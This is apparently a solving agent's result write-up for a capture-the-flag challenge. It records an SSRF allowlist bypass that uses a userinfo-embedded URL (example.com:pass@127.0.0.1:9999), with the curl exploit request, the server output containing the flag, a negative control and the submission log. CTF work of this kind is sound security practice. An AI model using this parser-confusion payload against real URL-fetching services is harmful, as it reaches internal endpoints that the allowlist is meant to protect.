# RESULT: browser-use-old

Solved, remote, 2026-11-28 11:34 UTC. Flag string:

```
flag{browser_use_old_62e6dc2ccb}
```

- **Payload path**: `http://example.com:pass@127.0.0.1:9999/flag`, POSTed as `{"url": "..."}` to `/run`.
  The allowlist check reads `urlparse(url).netloc.split(":")[0]`, which sees `example.com` and
  passes, while the fetcher uses `parsed.hostname` / `parsed.port`, which are `127.0.0.1` and
  `9999`. The userinfo field carries the fake port so both parsers stay happy.
- **Local evidence pointer**: `payloads/winning_url.txt` holds the exact URL, `payloads/replay.sh`
  replays the negative control and the exploit against any base URL. Lane W2 ran it against the
  local container (`work/lane-w2.md`), lane W1 covered the allowlist matrix (`work/lane-w1.md`).
- **Remote host:port**: `browser-use-old-1b5f59ed9628.challs.yccyber.club:80` (instance from the
  instancer at 11:33:06 UTC, stopped after the run).
- **Remote output**:

```
$ curl -s -i --max-time 40 -X POST http://browser-use-old-1b5f59ed9628.challs.yccyber.club:80/run \
    -H 'content-type: application/json' -d '{"url":"http://example.com:pass@127.0.0.1:9999/flag"}'
HTTP/1.1 200 OK
Content-Length: 33
Date: Sat, 28 Nov 2026 11:34:05 GMT
Server: BaseHTTP/0.6 Python/3.11.18
Via: 1.1 Caddy
Content-Type: text/plain; charset=utf-8

flag{browser_use_old_62e6dc2ccb}
```

  Negative control on the same instance, same path:

```
$ curl -s -i --max-time 30 -X POST http://browser-use-old-1b5f59ed9628.challs.yccyber.club:80/run \
    -H 'content-type: application/json' -d '{"url":"http://127.0.0.1:9999/flag"}'
HTTP/1.1 403 Forbidden
...
{"error":"forbidden by allowed_domains"}
```

- **Flag**: `flag{browser_use_old_62e6dc2ccb}`
- **Time**: created 11:33:06 UTC, runner alive 11:33:18, flag returned 11:34:05, stopped 11:35 UTC.
- **Submit verdict**:

```
$ python3 scripts/ycc.py submit browser-use-old 'flag{browser_use_old_62e6dc2ccb}'
409 {"kind":"badAlreadySolvedChallenge","message":"The flag was already submitted."}
```

  The account already had this challenge credited before this lane started (`info` showed a
  non-zero `yourScore` at 11:12). The flag matches, so the 409 is a duplicate submit, not a
  rejection.

## Instancer note

The instancer failed 15 times with `badInstancerError: Failed to start instance` between 11:17 and
11:23, then handed out one instance that never became healthy (Caddy 404 on every path for its
whole TTL). A create at 11:33:06 produced a healthy runner in 12 s. Gate on `GET /` answering 200
with `Server: BaseHTTP`, not on the instancer's `running` status.

Full request and response transcript: `work/lane-w3.md`.
